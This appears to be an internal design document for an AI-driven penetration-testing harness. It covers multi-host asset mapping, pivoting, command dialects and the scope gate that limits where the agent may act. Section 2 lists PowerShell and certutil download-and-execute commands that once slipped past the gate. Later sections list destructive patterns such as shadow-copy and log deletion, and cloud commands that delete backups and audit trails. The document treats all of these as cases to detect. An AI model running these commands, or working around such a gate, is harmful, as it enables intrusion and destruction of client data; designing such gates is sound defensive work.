# What "any target" requires

The bar in [goal.md](goal.md) says ANY TARGET, and the word is load-bearing: a
Linux host, a Windows domain, a web application, a busybox appliance with no
python, an embedded device, a container with no shell, a cloud tenancy with no
host in it at all.

Three assumptions stand between the harness and that word, and each one was
MEASURED rather than suspected. They are the same mistake at three depths: the
asset is assumed to be a machine, the shell is assumed to be bash, and the
environment is assumed to be an operating system.

## 1. Where the assumptions actually are


Not in the prompt. The prompt already assumes no single host and tells the agent
to re-derive the surface it is facing. It is in the data model, in four places,
and each one is checkable.

```
  COVERAGE HAS NO HOST AXIS
      redcat/index.py surface_coverage() is GROUP BY s.surface with no target
      in it. On a ten-host engagement that collapses ten hosts into one row:
      "web  calls=200  <- effort, no verdict" cannot say WHICH host was never
      reached. The query that is supposed to answer "what did we not cover"
      cannot express the question on more than one machine.

  EVERYTHING IS KEYED ON AN ADDRESS
      events.target is a string, taken from the first host the scope extractor
      resolved. classify.targetKey() returns host or host:port. An address is
      treated as the identity of the thing at that address.

  THERE IS NO VANTAGE POINT
      "10.0.5.7:445 answered" is recorded as a fact about the world. It is
      actually a fact about a RELATION: reachable FROM the attack host, over
      this route, at this time. After a pivot, every such fact is suspect in
      both directions -- things become reachable, and things stop being
      reachable. probes/position.md was meant to be exactly this and was never
      written.

  THE RUN DIRECTORY IS PER TARGET
      redcat5's unit was var/engagements/<engagement>/targets/<target>/, with
      its own state, its own board and its own budget per TARGET. So the unit
      of reasoning stayed one machine even though the unit of authorisation
      was a network.
```

One thing survives by accident and is worth keeping deliberately:
`verdicts.fingerprint()` normalises every IPv4 literal to the token `IP` before
hashing, so repeat detection still recognises the same command against a
renumbered host. That is the only place in the harness where an address is
already treated as incidental.

## 2. The shell is assumed to be bash, and that hole was open


Before the fix in this commit, the scope gate recognised indirection only in
POSIX shells. The Windows equivalents resolved to `untargeted`, which is
ALLOWED, while their shell counterparts resolved to `unverifiable`, which is
blocked:

```
  untargeted    powershell -enc SQBFAFgAKABOAGUAdwAtAE8AYg...
  untargeted    powershell -c "IEX (New-Object Net.WebClient).DownloadString($u)"
  untargeted    powershell -c "iwr $target/a.ps1 | iex"
  untargeted    certutil -urlcache -split -f %URL% out.exe
  untargeted    cmd /c "for /f %i in (hosts.txt) do @ping -n 1 %i"
  untargeted    copy \\dc01\sysvol\x.ps1 .
  ----
  unverifiable  base64 -d p.b64 | sh
```

A gate that knows one dialect fails OPEN on every other, and this is the layer
that may not. `iex` and `Invoke-Expression` are this dialect's `eval`;
`FromBase64String` is its `base64 -d`; `%VAR%` is its `$VAR`; `certutil
-urlcache`, `bitsadmin` and `mshta` are its `curl | sh`. A UNC path is a
destination in a position no URL rule looks at -- an ADDRESS there was caught by
the IPv4 safety net and a NAME was invisible.

Both are closed now, with the cases in `test/scope.test.ts`. The rest of this
document is not.

### What is still wrong, by layer


```
  THE TOKENIZER
      src/shlex.ts is POSIX word splitting, which is correct for the attack
      host and wrong for target-side text. PowerShell escapes with a BACKTICK,
      takes a literal single-quoted string where '' is an escaped quote,
      subexpressions are $( ) and @( ) and &{ }, and splatting is @args. cmd
      escapes with ^ and expands %VAR% and !VAR! under delayed expansion. The
      scope extractor reads tokens out of all of it with bash's rules, so a
      quoted destination can land in the wrong token.

  DESTRUCTIVE PATTERNS
      HOST_DESTRUCTIVE is POSIX only -- rm -rf /, mkfs, dd of=/dev/, shred,
      iptables -F, shutdown, userdel, truncate /var/log. That is correct for a
      Linux attack host and nothing else. TARGET_DESTRUCTIVE does carry Windows
      forms (net user /delete, Remove-Item -Recurse -Force, vssadmin delete
      shadows, wevtutil cl, cipher /w, format) and carries no macOS ones:
      diskutil eraseDisk, rm -rf /System/Volumes/Data, launchctl unload,
      spctl --master-disable.

  THE PROSE EXEMPTION
      describing.ts strips heredoc bodies fed to cat/tee/printf/echo.
      PowerShell's here-string is @" ... "@ and its writers are Set-Content,
      Out-File and Add-Content; verdicts.MEMORY matches >> and `tee -a`. So a
      memory write performed in the other dialect is not exempt, and a
      here-string body is scanned as if it were commands.

  SURFACE LABELS
      config/surfaces.toml [match] names Linux-side tools. Commands run ON a
      Windows target read Get-ChildItem, whoami /priv, reg query, wmic,
      Get-ADUser, Get-LocalGroupMember -- and match nothing, so they land in
      `other`. `other` is SUBTRACTED before complexity is scored, so a Windows
      post-exploitation phase scores LOW complexity, which scales the
      per-hypothesis budget DOWN on the target type whose surfaces cannot be
      named. That is the same defect that was found and fixed for Linux
      privilege escalation, unfixed on the other side.

  OUTCOME CLASSIFICATION
      The `tooling` rule is bash: `command not found`, a Python traceback,
      `segmentation fault`. Windows says `is not recognized as an internal or
      external command` and `The term '...' is not recognized as the name of a
      cmdlet`, and PowerShell errors carry CategoryInfo and
      FullyQualifiedErrorId. None of those match, so a Windows tooling failure
      exits 0 with output and lands in `ran-clean` -- counted as an experiment
      that ran, which is exactly the measurement defect the evidence axis
      exists to prevent, reintroduced on the other platform.

      The same applies to the refusal side: `Access to the path ... is denied`,
      `UnauthorizedAccessException`, and `Access is denied.` from cmd are
      mechanism refusals and match nothing.

  PATHS
      The control-file check and the run-directory containment check (Phase 1)
      compare POSIX prefixes. Windows adds backslashes, drive letters, UNC
      roots, 8.3 short names, and case-insensitive comparison; macOS adds a
      case-insensitive filesystem by default. A containment check that does not
      resolve those is decorative on anything but Linux.

  NO-PTY
      `inconclusive / no-pty` matches termios errors and `not a tty`. The
      Windows equivalent is not a PTY problem at all -- it is a missing
      interactive host, and the fix is different (Enter-PSSession, a proper
      WinRM channel, or ConPTY), so it needs its own class rather than being
      folded into this one.
```

## 3. The asset is not a machine

BUILT: `src/asset.ts` (the three identifier classes and the merge/split/multi-homed
decision) and `src/map.ts` (the graph, and the re-keying a merge performs).


An asset is identified by evidence that survives renumbering. An address is one
more observation ABOUT it, scoped to a vantage point.

```
  STRONG -- one match merges two addresses into one asset
      SSH host key fingerprint
      TLS certificate fingerprint, and its subject and SANs
      SMB machine SID, server GUID, NetBIOS and DNS name
      machine GUID / product ID from a shell
      a marker we planted ourselves, once we have write access: the cheapest
      and most certain identifier there is, and the only one we control

  CORROBORATING -- never merges alone, raises confidence
      MAC address, on the same L2 segment
      Kerberos SPNs registered to the host
      OS build number plus boot time, correlated across observations
      HTTP Server, X-Powered-By, an app build hash, a favicon hash
      an open-port fingerprint, in the same order with the same banners

  DISQUALIFYING -- the signals that mean DO NOT merge
      different host key for the same name  -> a proxy, a load balancer, or
                                               someone else's host
      two addresses answering simultaneously with the same strong id
                                            -> multi-homed, which is a merge
                                               with TWO interfaces, not one
                                               address
```

Why it matters more on a pivot than anywhere else: the far side of a tunnel
renumbers the SAME machine. A host that was `10.10.15.42` from outside is
`172.16.3.8` from the foothold, and under address-keying that is two assets, two
coverage rows, two budgets, and a board that can open the same hypothesis twice
without noticing.

## 4. The map is a graph, and the gap is a path in it

BUILT: `map.path()` is Dijkstra over the trust edges, weighted `cost / gain`, so
the loop's own ranking is computed rather than judged.


The privilege map the loop already asks for -- current position to objective, every
hop between -- is a path query the moment there is more than one machine.

```
  NODES        assets, identified as above

  NODE FACTS   addresses, per vantage point
               names, OS, roles, domain membership
               services, and for each service what it CAN DO (the inventory)

  REACHABILITY EDGES
               from VANTAGE v, asset A is reachable on ports P, via route R
               (interface, tunnel, proxy chain), observed at time T.
               A reachability fact without a vantage is not a fact.

  TRUST EDGES  credential C authenticates to asset A as principal P
               asset A trusts domain D; principal P is local admin on A
               we hold a session on A as user U
               A can reach B even though WE cannot -- the most valuable edge
               on the graph, and the reason to enumerate from every foothold

  THE GAP      the shortest path from our current position to the objective,
               weighted by what each hop costs and what it would gain. The
               ranking formula the loop already uses -- confidence x gap
               closed / cost -- becomes computable over this graph instead of
               being a judgement the agent makes from prose.
```

This is also what makes the direction good rather than merely parallel. Without
the graph, "which host next" is answered by recency. With it, it is answered by
which asset most shortens the path to the objective.

## 5. The channel, which penelope already keeps

BUILT: `src/channel.ts` is a client for that socket and nothing more, and
`ext/channel.ts` exposes it as `rc_sessions`, `rc_exec`, `rc_intent` and
`rc_vantage`.


The design above asks for a channel record -- asset, how we reach it, which
dialect it answers, which vantage it is from. penelope 0.21.0 already keeps all of
it, and exposes it over a unix socket, so this is a thing to READ rather than a
thing to build.

```
  penelope.py:2122   self.ip = _socket.getpeername()[0]
                     the remote address, bound AT CONNECTION TIME. Not parsed
                     out of a prompt, which matters: a target's shell output is
                     attacker-controlled text relative to us, and a compromised
                     host can lie about where it is.
  penelope.py:2345   hostname, OS, system, arch, user -- it runs its own identity
      ..2386         probe, and the Windows branch parses `Host Name:` and
                     `OS Name:`, the same strings the host-identified classify
                     rule matches.
  penelope.py:2215   self.name = f"{hostname}{ip}{system}"  -- a channel id
  penelope.py:2235   self.directory = basedir/"sessions"/name -- per-session logs
  penelope.py:6082   a JSON server on a unix socket, started as a daemon thread
  penelope.py:6085   the socket path is ~/.penelope/mcp.sock, so it follows HOME
```

The socket's methods are the API this harness needs:

```
  list_sessions      id, name, ip, port, type, subtype, source,
                     hostname, system, arch, cwd
  get_session_info
  exec               run a command IN a named session and get the result
  upload / download
  kill_session
```

`exec` is the one that collapses the problem. A target-side command sent through
it runs on a channel whose id, address, hostname and OS are already known, so the
vantage comes for free, the dialect detection has somewhere to put its answer, and
nothing is inferred from shell banter. The command still passes `tool_call` like
any other, so `decide()` governs it unchanged.

Two operational facts, both verified rather than assumed:

```
  HOME RELOCATES IT.  `HOME=<rundir>/channels penelope -i tun0 -p 4444` puts the
  socket and every session log inside the run directory, which Phase 1 requires
  and which the default does not: the default is ~/.penelope, in the operator's
  home, where a client's session transcripts would outlive the engagement.

  DO NOT SUDO IT.  penelope.py:5666 reads SUDO_USER before HOME and resolves the
  home directory from it, so `sudo penelope` writes to the invoking user's home
  and ignores the relocation entirely. Bind a port above 1024, or grant
  CAP_NET_BIND_SERVICE, rather than reaching for sudo.
```

The companion `mcp_penelope.py` is not installed on Kali, so the socket is spoken
to directly with JSON. That is simpler than an MCP client, not harder.

## 6. What happens when the address changes

BUILT, three of four: a pivot keeps every old edge and demands re-enumeration
(`map.pivot`), a known asset at a new address merges and re-keys
(`map.identify` -> merge), and a reused address splits (`map.identify` -> split).
Our own address is resolved by `src/vantage.ts` per pivot rather than cached.


Four distinct events, and they need different answers.

```
  WE PIVOT, SO OUR VANTAGE CHANGES
      Every reachability edge from the old vantage stays true and stays
      labelled with that vantage; nothing is deleted. What is required is
      RE-ENUMERATION from the new one, because the newly reachable set is the
      entire reason the pivot was worth making. The inventory gate applies
      again at the new position: a new vantage is a new asset surface, so new
      facts are arriving again and Initial Access from here is braked until
      they stop.

  A KNOWN ASSET APPEARS AT A NEW ADDRESS
      Match on a strong identifier, merge, and re-key the accounting. Merging
      must move coverage, effort and the board with it, or a merge halves the
      recorded effort and the next decision is made on a number that is wrong
      by a factor of two.

  OUR OWN ADDRESS CHANGES
      A new tunnel, a renewed DHCP lease, a second interface. Three things
      depend on it and all three are already in the code: the scope exemption
      for our own address, the listener-binding warning that names the
      interface, and the callback address a payload is given. redcat5 resolved
      this with `ip route get <target>`, which answers both questions at once
      and is authoritative when more than one tunnel is up. That resolution
      has to be RE-RUN per pivot, not cached per run.

  THE ADDRESS IS REUSED BY A DIFFERENT MACHINE
      DHCP, a rebuilt host, or a NAT. This is the dangerous one, because
      nothing errors: the old facts are simply wrong now. A strong identifier
      that CHANGES for the same address is the signal, and the response is to
      split the asset, not to update it -- the old observations belong to the
      old machine and deleting them would silently rewrite history.
```

The scope side of this is already decided and already built: scope follows a
pivot, derived from the route table as ranges rather than as literals, because
the far side of each hop is created at run time. The control is DISCLOSURE -- the
report names the ranges entered by derivation -- and not refusal. What is missing
is not the permission to go there; it is the map of what is there.

## 7. The process names an intent, not a command

BUILT: `src/intent.ts`. Eight intents, 32 resolutions, each with the dialect it
belongs to, a predicate over the channel's capabilities, a quality rank and a
parser that emits a normalised fact.


A dialect table is not enough, because the spread is not only in syntax. busybox
has no python and usually no `ss`; AIX has `oslevel` and BSD `ps` flags; macOS has
`sw_vers` and no `/proc`; a distroless container may have no shell at all beyond
what the exploit brought; PowerShell in Constrained Language Mode runs cmdlets and
refuses .NET type access. A process that names commands cannot generalise across
those, however many dialects its table has.

```
  WRONG                               RIGHT
  -----                               -----
  "run ss -tlnup"                     "list the listening sockets"
  the process names a COMMAND         the process names an INTENT
  one target type works               the channel resolves it to whatever
  everything else is a gap            works here, or says it cannot
```

That is the same rule the knowledge base already follows -- route by the QUESTION,
never by the service in front of you -- applied one layer down, to the commands
instead of the references.

### Probe, do not assume

One cheap probe when a channel opens, cached on the channel, re-run after a shell
upgrade because a PTY changes what works:

```
  shell          sh, ash, bash, ksh, zsh, PowerShell, cmd
  userland       GNU, BSD, busybox, Windows -- the flags differ more than the
                 commands do, and `ps aux` against `ps -ef` is the usual first
                 casualty
  interpreters   python3, python, perl, awk, or sh alone
  privilege      who we are and what we can read
  /proc          present or absent, which decides half the fallbacks
```

### An intent vocabulary, resolved per channel

The resolutions are ordered by the quality of the evidence they produce, not by
preference, and the list is short because it is keyed by QUESTION:

```
  listening sockets   ss -tlnup | netstat -tulpn | netstat -an |
                      lsof -nP -iTCP -sTCP:LISTEN | cat /proc/net/tcp |
                      Get-NetTCPConnection
  processes           ps -eo pid,user,args | ps aux | ps -ef |
                      cat /proc/*/cmdline | Get-Process | tasklist /v
  our identity        id | whoami /all | cat /proc/self/status | $env:USERNAME
  host identity       uname -a | cat /etc/os-release | sw_vers | oslevel |
                      systeminfo | ver
  interfaces          ip -o a | ifconfig -a | cat /proc/net/fib_trie |
                      Get-NetIPAddress | ipconfig /all
  routes              ip route | netstat -rn | route print
  neighbours          ip neigh | arp -an | Get-NetNeighbor | arp -a
  setuid binaries     find / -perm -4000 -type f | find / -perm -u+s -type f
```

### Canonical facts, not canonical text

`/proc/net/tcp` is hexadecimal and will never match a regex written for `LISTEN`.
So a resolution emits a NORMALISED fact rather than text to be pattern-matched,
and the harness can do that because it knows which resolution it ran.

This supersedes part of what was added for foothold enumeration: the
`listening-socket` and `host-identified` classification rules match the output of
particular commands, which is the same overfitting one layer down. They stay as a
FLOOR for a command the agent typed without declaring an intent, and the intent
layer is what covers the rest.

### "Nothing here can answer that" is a fact, not a failure

When no resolution works on a channel, that is a property of the ASSET and it is
exactly what parking a hypothesis needs: the result is inconclusive with the
missing capability named, rather than a false negative about the target. A
distroless container with no shell is not a dead end; it is a described one.

### The shape of the fix


BUILT: `src/dialect.ts` and `src/intent.ts`.

Not a dialect flag. A target does not have one shell: a Windows host reached
over WinRM answers PowerShell, the same host through an SMB exec answers cmd,
and a web shell on it may answer either. The dialect is a property of the
CHANNEL, not of the asset.

```
  DETECT, DO NOT ASK      the first command through a new channel establishes
                          the dialect from its answer, and the channel carries
                          it afterwards. `echo $0` / `$PSVersionTable` / `ver`
                          are cheap and the answers are unambiguous.

  CHANNEL IS A FIRST-CLASS THING
                          asset + how we reach it + which dialect it answers +
                          which vantage it is from. The asset map already needs
                          the first and the last (generalise.md); the dialect
                          belongs on the same record.

  RULES CARRY A DIALECT   a classify rule, a destructive pattern and an
                          indirection form each apply to one or more dialects.
                          A rule with no dialect is a rule claiming to be
                          universal, and `permission denied` already proved
                          what happens when a rule is applied where it does not
                          belong.

  THE GATE STAYS DIALECT-BLIND WHERE IT MUST
                          scope extraction must recognise a destination in ANY
                          dialect, because an unrecognised dialect is a gap in
                          the only control standing between the model and the
                          network. Union of all dialects there, never a
                          selection.
```

The asymmetry in that last pair is the point. For SAFETY, breadth: match every
dialect's way of hiding a destination, and accept false positives. For
MEASUREMENT, precision: a rule that fires in the wrong dialect produces a wrong
number, which is worse than no number.
## 8. A tenancy has no host at all


BUILT: `src/cloud.ts`, and the `[scope.cloud]` block in the engagement record.

"Any environment" includes cloud, and cloud breaks four of this document's
assumptions rather than extending them. Measured first, because the scope gate WAS
silent on every one of these -- they all resolved to `untargeted`, which is
allowed, and a command against the wrong account looked identical to one against
the right account with no error to notice afterwards. `CloudScope` answers that
one now and `unverifiable` BLOCKS, because the blast radius here is somebody's
whole tenancy rather than one machine:

```
  untargeted   aws s3 ls s3://client-backups --recursive
  untargeted   aws sts get-caller-identity
  untargeted   az vm list --subscription <id>
  untargeted   gcloud compute instances list --project client-prod
  untargeted   kubectl get secrets -A
  untargeted   aws s3 rm s3://client-backups --recursive
  untargeted   aws cloudtrail delete-trail --name main
```

The destructive ones are blocked now, by a rule of their own and one that a lab
profile cannot relax -- a lab resets a machine and nobody resets an account. The
rest is design, and the four assumptions are these:

```
  THE ASSET IS A PRINCIPAL, NOT A MACHINE
      An ARN, a resource id, a tenant plus subscription plus object id. A host
      key fingerprint and a machine SID identify nothing here, and the strong
      identifiers in section 2 do not apply. `aws sts get-caller-identity` is
      this world's `id`.

  SCOPE IS NOT AN ADDRESS RANGE
      It is an account, a subscription, a project, a region, an ARN prefix. The
      Scope class knows hosts and CIDRs and nothing else, so an engagement scoped
      to one AWS account cannot say so, and a command against the wrong account
      looks identical to a command against the right one.

  LATERAL MOVEMENT IS ROLE ASSUMPTION
      sts:AssumeRole, `az login --identity`, workload identity federation. The
      vantage is a CREDENTIAL, not a network position, and the pivot leaves no
      route in the route table for pivot.py to read.

  REACHABILITY IS PERMISSION, NOT ROUTING
      There is no `ip route get`. The map's reachability edge becomes "principal
      P may call action A on resource R", which is what an enumeration of IAM
      actually produces -- and the most valuable edge is still the one section 3
      names: this principal can reach something we cannot.
```

Two things cloud makes BETTER, and they are worth saying because they are rare:

```
  ATTRIBUTION IS AUTOMATIC.  Every API call lands in CloudTrail, the Activity Log
  or Cloud Audit Logs with a source address and a user agent, so the client can
  match what they saw to what was authorised without us building anything. That
  is the egress requirement satisfied by the platform -- and it is also why
  stopping a trail is destruction of the DELIVERABLE and not only of the tenancy.

  THE METADATA SERVICE IS THE BRIDGE.  169.254.169.254 is where the host world
  and the cloud world meet: an SSRF becomes a credential becomes a tenancy. The
  ssrf label already matches it, so the one path that crosses between the two
  models is the one already visible.
```

And one cost: enumeration spends money. A broad CloudWatch, Config or Athena query
bills the client, so "we enumerated thoroughly" can arrive as an invoice. BUILT:
`cloud.cost()` scores a command by the OPERATION it names rather than by the
product, and the `spend` stage in `pacing.ts` warns at half the engagement's
budget and blocks at it. Relative units, not money -- the real price depends on a
tenancy nobody here can see, so what the number is for is a threshold and a line
in the report.

## 9. Budget, pace and parallelism across assets


```
  PER-HYPOTHESIS BUDGET      scales on observed complexity -- hosts, segments,
                             auth realms, credential-chain depth -- which is the
                             right input, and `map.complexity()` now WRITES
                             state.complexity.band from the map on every result.
                             Before that nothing wrote it, so every budget
                             scaled at `medium`: a single web host and a
                             five-host two-domain forest got the same one.

  PER-ASSET EFFORT           BUILT (map.Asset.spent, and a merge moves it).
                             Before it: a run could spend its whole budget
                             on one host of twenty and no counter notices,
                             because coverage has no host axis.

  PARALLEL ACROSS HOSTS      the cheapest wall-clock there is: ten hosts
                             enumerate concurrently or they enumerate for ten
                             times as long. PARTLY BUILT. The background shell
                             (src/bgshell.ts) and the two sub-agents
                             (src/subagent.ts) exist, and parallelism is MEASURED
                             from tool calls actually in flight rather than
                             inferred. `ctx.fork` is NOT available: pi's fork
                             replaces the session rather than running one beside
                             it, so independent HYPOTHESES still cannot run in
                             parallel.

  RATE LIMITING              BUILT per asset. The burst counter was a single
                             global bucket with one `target` field, which on a
                             network is wrong in BOTH directions: it throttled a
                             ten-host sweep as if every request went to one host,
                             and it missed ten times the load on one host
                             arriving from ten workers. And a credential's
                             attempts are counted per PRINCIPAL beside it, which
                             is how a lockout policy counts and what the
                             per-asset bucket still cannot see.
```

## 10. What this changes in the plan


The run directory layout stated in the checklist was per-target, which bakes in
exactly the assumption this document is about. It becomes engagement-scoped, with
assets inside it:

```
  var/runs/<engagement>/
      logs/           state.json, the harness's own records
      sessions/       pi's session JSONL
      recon/          collected and ORGANISED information
          map.json      the asset graph: nodes, addresses per vantage,
                        reachability and trust edges
          assets/<id>/  per-asset inventory: what it can do, what we hold
      findings/
      loot/
      tmp/
      journal.md worldmodel.md hypotheses.md recall.md
```

One board, one budget and one map for the engagement; the asset is a dimension of
the data rather than a directory with its own state. That is the change that makes
"which host next" answerable at all.
